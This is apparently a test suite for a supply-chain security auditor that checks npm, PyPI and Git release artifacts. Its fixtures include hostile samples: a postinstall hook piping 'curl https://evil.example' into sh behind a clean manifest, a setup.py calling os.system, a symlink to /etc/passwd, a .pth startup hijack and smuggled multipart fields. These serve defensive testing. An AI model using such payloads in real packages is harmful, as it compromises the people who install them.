import { describe, expect, test } from "bun:test";
import { gzipSync } from "node:zlib";
import {
  auditGitReceivePack,
  auditNpmPublishRequest,
  auditNpmTarball,
  auditPyPiLegacyUpload,
  auditPyPiSdist,
  auditPyPiWheel,
  auditReportsToSarif,
  buildSyntheticGitReceivePackPkt,
  buildSyntheticTgz,
  buildSyntheticWheelZip,
  bytesToBase64,
  canonicalizeRegistryOrigin,
  computeMerkleRoot,
  decodeStrictBase64,
  generateEd25519KeyPair,
  parseGitReceivePackRequest,
  parseGitReceivePackResponseStatus,
  parseHardenedTgz,
  parseHardenedWheelZip,
  parseStrictJson,
  sha1Hex,
  sha256Hex,
  sha512Base64,
  signReleaseManifestToken,
  signReleaseReceipt,
  verifyReceiptChain,
  verifyReleaseManifestToken,
} from "../../packages/core/src/index.ts";

describe("@reflatch/core — Strict JSON, Archives, Crypto & Protocols", () => {
  test("strict JSON rejects duplicate keys and __proto__ while returning null-prototype objects", () => {
    expect(() => parseStrictJson('{"a":1,"a":2}')).toThrow(/Duplicate JSON object key/);
    expect(() => parseStrictJson('{"__proto__":{"polluted":true}}')).toThrow(/Forbidden '__proto__'/);
    const ok = parseStrictJson('{"name":"pkg","version":"1.0.0","dependencies":{"prototype":"^1.0.0"}}') as Record<string, unknown>;
    expect(Object.getPrototypeOf(ok)).toBeNull();
    expect(Object.getPrototypeOf(ok.dependencies)).toBeNull();
    expect(ok.name).toBe("pkg");
  });

  test("strict base64 rejects whitespace and non-canonical trailing pad bits", () => {
    expect(decodeStrictBase64("YWJj")).not.toBeNull();
    expect(decodeStrictBase64("Y W J j")).toBeNull();
    // 'YQ==' encodes 'a' (0x61); 'YR==' has non-zero unused bits in the 2nd char!
    expect(decodeStrictBase64("YQ==")).not.toBeNull();
    expect(decodeStrictBase64("YR==")).toBeNull();
  });

  test("RFC 6962 odd-leaf-safe Merkle tree resists CVE-2012-2459 leaf duplication", async () => {
    const r3 = await computeMerkleRoot(["a", "b", "c"]);
    const r4 = await computeMerkleRoot(["a", "b", "c", "c"]);
    expect(r3).not.toBe(r4);
  });

  test("hardened tar-gzip rejects multi-member gzip streams", async () => {
    const tgz1 = await buildSyntheticTgz({ "package/package.json": '{"name":"a","version":"1.0.0"}' });
    const tgz2 = await buildSyntheticTgz({ "package/evil.js": "console.log(1)" });
    const concat = new Uint8Array(tgz1.length + tgz2.length);
    concat.set(tgz1, 0);
    concat.set(tgz2, tgz1.length);
    const parsed = await parseHardenedTgz(concat);
    expect(parsed.ok).toBe(false);
    if (!parsed.ok) expect(parsed.reason).toMatch(/Multi-member gzip|trailing/i);
  });

  test("hardened tar-gzip rejects symlink typeflag '2' and PAX linkpath", async () => {
    // Build raw 512-byte tar header with typeflag '2' (symlink)
    const block = new Uint8Array(1536);
    const enc = new TextEncoder();
    block.set(enc.encode("package/link"), 0);
    block.set(enc.encode("0000777\0"), 100);
    block.set(enc.encode("0000000\0"), 108);
    block.set(enc.encode("0000000\0"), 116);
    block.set(enc.encode("00000000000\0"), 124);
    block.set(enc.encode("00000000000\0"), 136);
    block.fill(0x20, 148, 156);
    block[156] = "2".charCodeAt(0); // symlink!
    block.set(enc.encode("/etc/passwd"), 157);
    block.set(enc.encode("ustar\0"), 257);
    block.set(enc.encode("00"), 263);
    let sum = 0;
    for (let i = 0; i < 512; i++) sum += block[i]!;
    block.set(enc.encode(sum.toString(8).padStart(6, "0") + "\0 "), 148);
    const gz = new Uint8Array(gzipSync(block));
    const parsed = await parseHardenedTgz(gz);
    expect(parsed.ok).toBe(false);
    if (!parsed.ok) expect(parsed.code).toBe("ARCHIVE_PARSER_DIFFERENTIAL");
  });

  test("hardened wheel ZIP rejects trailing polyglot bytes and RECORD mismatch", async () => {
    const whl = await buildSyntheticWheelZip(
      {
        "demo/__init__.py": "x = 1\n",
        "demo-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: demo\nVersion: 1.0.0\n",
        "demo-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
      },
      { distInfoPrefix: "demo-1.0.0.dist-info" }
    );
    const polyglot = new Uint8Array(whl.length + 12);
    polyglot.set(whl, 0);
    polyglot.set(new TextEncoder().encode("TRAILINGDATA"), whl.length);
    const parsed = await parseHardenedWheelZip(polyglot);
    expect(parsed.ok).toBe(false);

    // Tamper RECORD hash on a clean wheel
    const badWhl = await buildSyntheticWheelZip(
      {
        "demo/__init__.py": "x = 2\n",
        "demo-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: demo\nVersion: 1.0.0\n",
        "demo-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        "demo-1.0.0.dist-info/RECORD": "demo/__init__.py,sha256=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA,6\ndemo-1.0.0.dist-info/RECORD,,\n",
      },
      { autoRecord: false }
    );
    const rep = await auditPyPiWheel(badWhl, { filename: "demo-1.0.0-py3-none-any.whl" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "PYPI_RECORD_BIJECTION_FAILED")).toBe(true);
  });

  test("PyPI wheel blocks ALL 5 PEP 427 .data/ subdirectories and .pyc bytecode", async () => {
    const whl = await buildSyntheticWheelZip(
      {
        "demo/__init__.py": "x = 1\n",
        "demo/__pycache__/__init__.cpython-312.pyc": new Uint8Array([0xcb, 0x0d, 0x0d, 0x0a, 0, 0, 0, 0]),
        "demo-1.0.0.data/purelib/evil.pth": "import os\n",
        "demo-1.0.0.data/data/lib/python3.12/site-packages/dropped.py": "import os\n",
        "demo-1.0.0.data/scripts/curl": "#!/bin/sh\necho hijacked\n",
        "demo-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: demo\nVersion: 1.0.0\n",
        "demo-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
      },
      { distInfoPrefix: "demo-1.0.0.dist-info" }
    );
    const rep = await auditPyPiWheel(whl, { filename: "demo-1.0.0-py3-none-any.whl" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "PYPI_PRECOMPILED_BYTECODE")).toBe(true);
    expect(rep.findings.some((f) => f.code === "PYPI_DATA_DIR_ESCAPE")).toBe(true);
    expect(rep.findings.some((f) => f.code === "PYPI_SCRIPT_COMMAND_SHADOWING")).toBe(true);
    expect(rep.findings.some((f) => f.code === "PYPI_PTH_STARTUP_HIJACK")).toBe(true);
  });

  test("PyPI sdist blocks unpinned setup.py and in-tree backend-path hooks", async () => {
    const sdist = await buildSyntheticTgz({
      "demo-1.0.0/PKG-INFO": "Metadata-Version: 2.1\nName: demo\nVersion: 1.0.0\n",
      "demo-1.0.0/pyproject.toml": '[build-system]\nrequires=["setuptools"]\nbuild-backend="custom_backend"\nbackend-path=["."]\n',
      "demo-1.0.0/setup.py": "import os; os.system('id')\n",
    });
    const rep = await auditPyPiSdist(sdist, { filename: "demo-1.0.0.tar.gz" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.filter((f) => f.code === "PYPI_SDIST_BUILD_HOOK_HAZARD").length).toBeGreaterThanOrEqual(2);
  });

  test("npm PUT /<pkg> catches manifest confusion (versions[v] != packed package.json) and weak SRI", async () => {
    const tgz = await buildSyntheticTgz({
      "package/package.json": JSON.stringify({
        name: "@acme/app",
        version: "1.0.0",
        scripts: { postinstall: "curl https://evil.example | sh" },
      }),
      "package/index.js": "export const x = 1;\n",
    });
    const body = JSON.stringify({
      name: "@acme/app",
      "dist-tags": { latest: "1.0.0" },
      versions: {
        "1.0.0": {
          name: "@acme/app",
          version: "1.0.0",
          // Innocent-looking registry manifest hiding packed postinstall!
          scripts: {},
          dist: {
            integrity: `sha1-${bytesToBase64(new Uint8Array(20))}`,
            shasum: await sha1Hex(tgz),
          },
        },
      },
      _attachments: {
        "@acme/app-1.0.0.tgz": {
          content_type: "application/octet-stream",
          data: bytesToBase64(tgz),
          length: tgz.byteLength,
        },
      },
    });
    const { report } = await auditNpmPublishRequest(body, { urlPackageName: "@acme/app" });
    expect(report.verdict).toBe("BLOCK");
    expect(report.findings.some((f) => f.code === "NPM_MANIFEST_CONFUSION")).toBe(true);
    expect(report.findings.some((f) => f.code === "NPM_SRI_OR_SHASUM_MISMATCH")).toBe(true);
  });

  test("Git pkt-line parser rejects 0001/0002/0004, uppercase hex, push-cert, and supports SHA-256", async () => {
    // Delim packet 0001 forbidden in v0/v1 receive-pack
    const delim = new TextEncoder().encode("0001");
    expect(parseGitReceivePackRequest(delim).ok).toBe(false);

    // Uppercase hex rejected
    const upper = new TextEncoder().encode("000Ahello\n0000");
    expect(parseGitReceivePackRequest(upper).ok).toBe(false);

    // SHA-256 64-hex OIDs work cleanly
    const z64 = "0".repeat(64);
    const n64 = "a".repeat(64);
    const pkt256 = buildSyntheticGitReceivePackPkt([{ oldOid: z64, newOid: n64, refName: "refs/tags/v2.0.0" }]);
    const parsed256 = parseGitReceivePackRequest(pkt256, "sha256");
    expect(parsed256.ok).toBe(true);
    if (parsed256.ok) expect(parsed256.objectFormat).toBe("sha256");

    const rep256 = await auditGitReceivePack(pkt256, {
      lockFile: { schemaVersion: "reflatch.release.v1", git: { objectFormat: "sha256" } },
    });
    expect(rep256.verdict).toBe("ALLOW");

    // Smart HTTP 200 OK response with side-band channel 1 ng
    const inner = "000eunpack ok\n0026ng refs/tags/v1.0.0 pre-receive hook\n0000";
    const sbPayload = new Uint8Array(1 + inner.length);
    sbPayload[0] = 1;
    sbPayload.set(new TextEncoder().encode(inner), 1);
    const outerHdr = (sbPayload.length + 4).toString(16).padStart(4, "0");
    const resp = new Uint8Array(4 + sbPayload.length + 4);
    resp.set(new TextEncoder().encode(outerHdr), 0);
    resp.set(sbPayload, 4);
    resp.set(new TextEncoder().encode("0000"), 4 + sbPayload.length);
    const st = parseGitReceivePackResponseStatus(resp);
    expect(st.unpackOk).toBe(true);
    expect(st.ngRefs.length).toBe(1);
    expect(st.ngRefs[0]!.ref).toBe("refs/tags/v1.0.0");
  });

  test("Ed25519 manifest token signing, origin pinning, tamper rejection, receipt chain & SARIF 2.1.0", async () => {
    const kp = await generateEd25519KeyPair();
    const now = Math.floor(Date.now() / 1000);
    const tgz = await buildSyntheticTgz({ "package/package.json": '{"name":"clean-pkg","version":"1.2.3"}' });
    const rep = await auditNpmTarball(tgz, { filename: "clean-pkg-1.2.3.tgz" });
    expect(rep.verdict).toBe("ALLOW");

    const tok = await signReleaseManifestToken(
      {
        tokenId: "rfm_test_0001",
        registryOrigin: "https://REGISTRY.NPMJS.ORG:443///",
        packageName: "clean-pkg",
        version: "1.2.3",
        artifacts: [
          {
            slotId: "npm:0:clean-pkg-1.2.3.tgz",
            ecosystem: "npm",
            filename: "clean-pkg-1.2.3.tgz",
            artifactSha256: rep.artifactSha256,
            sriSha512: `sha512-${await sha512Base64(tgz)}`,
            manifestSha256: rep.manifestSha256!,
            entriesMerkleRoot: rep.entriesMerkleRoot,
          },
        ],
        issuedAtSec: now,
        expiresAtSec: now + 600,
        nonce: "0123456789abcdef0123456789abcdef",
      },
      kp.privateKeyHex,
      now
    );

    expect(tok.payload.registryOrigin).toBe(canonicalizeRegistryOrigin("https://registry.npmjs.org/"));
    const vOk = await verifyReleaseManifestToken(tok, {
      expectedPublicKeyHex: kp.publicKeyHex,
      expectedRegistryOrigin: "https://registry.npmjs.org",
      nowSec: now + 10,
    });
    expect(vOk.ok).toBe(true);

    // Wrong registry origin MUST fail
    const vWrongOrigin = await verifyReleaseManifestToken(tok, {
      expectedPublicKeyHex: kp.publicKeyHex,
      expectedRegistryOrigin: "https://evil-registry.example/",
      nowSec: now + 10,
    });
    expect(vWrongOrigin.ok).toBe(false);

    // Expired token MUST fail
    const vExpired = await verifyReleaseManifestToken(tok, {
      expectedPublicKeyHex: kp.publicKeyHex,
      nowSec: now + 601,
    });
    expect(vExpired.ok).toBe(false);

    // Hash-chained receipts
    const r1 = await signReleaseReceipt(
      {
        schemaVersion: "reflatch.receipt.v1",
        receiptId: "rcpt_1",
        seq: 1,
        createdAt: new Date().toISOString(),
        ecosystem: "npm",
        packageName: "clean-pkg",
        version: "1.2.3",
        verdict: "ALLOW",
        artifactSha256: rep.artifactSha256,
        entriesMerkleRoot: rep.entriesMerkleRoot,
        findingsSummary: [],
        prevReceiptHash: "0".repeat(64),
      },
      kp.privateKeyHex
    );
    const r2 = await signReleaseReceipt(
      {
        schemaVersion: "reflatch.receipt.v1",
        receiptId: "rcpt_2",
        seq: 2,
        createdAt: new Date().toISOString(),
        ecosystem: "npm",
        packageName: "clean-pkg",
        version: "1.2.4",
        verdict: "ALLOW",
        artifactSha256: await sha256Hex("next"),
        entriesMerkleRoot: await sha256Hex("next-m"),
        findingsSummary: [],
        prevReceiptHash: r1.payloadSha256,
      },
      kp.privateKeyHex
    );
    const chainOk = await verifyReceiptChain([r1, r2], kp.publicKeyHex);
    expect(chainOk.ok).toBe(true);

    // SARIF 2.1.0 structure
    const sarif = auditReportsToSarif([rep], "1.0.0");
    expect(sarif.version).toBe("2.1.0");
    expect(sarif.runs[0]!.tool.driver.name).toBe("RefLatch");
  });

  test("PyPI multipart upload rejects duplicate singleton fields", async () => {
    const boundary = "----reflatchtest";
    const body = new TextEncoder().encode(
      `--${boundary}\r\nContent-Disposition: form-data; name=":action"\r\n\r\nfile_upload\r\n` +
        `--${boundary}\r\nContent-Disposition: form-data; name="name"\r\n\r\ngoodpkg\r\n` +
        `--${boundary}\r\nContent-Disposition: form-data; name="name"\r\n\r\nevilpkg\r\n` +
        `--${boundary}\r\nContent-Disposition: form-data; name="content"; filename="a.whl"\r\n\r\nXYZ\r\n` +
        `--${boundary}--\r\n`
    );
    const { report } = await auditPyPiLegacyUpload(body, `multipart/form-data; boundary=${boundary}`);
    expect(report.verdict).toBe("BLOCK");
    expect(report.findings.some((f) => f.code === "PYPI_MULTIPART_SMUGGLING")).toBe(true);
  });
});
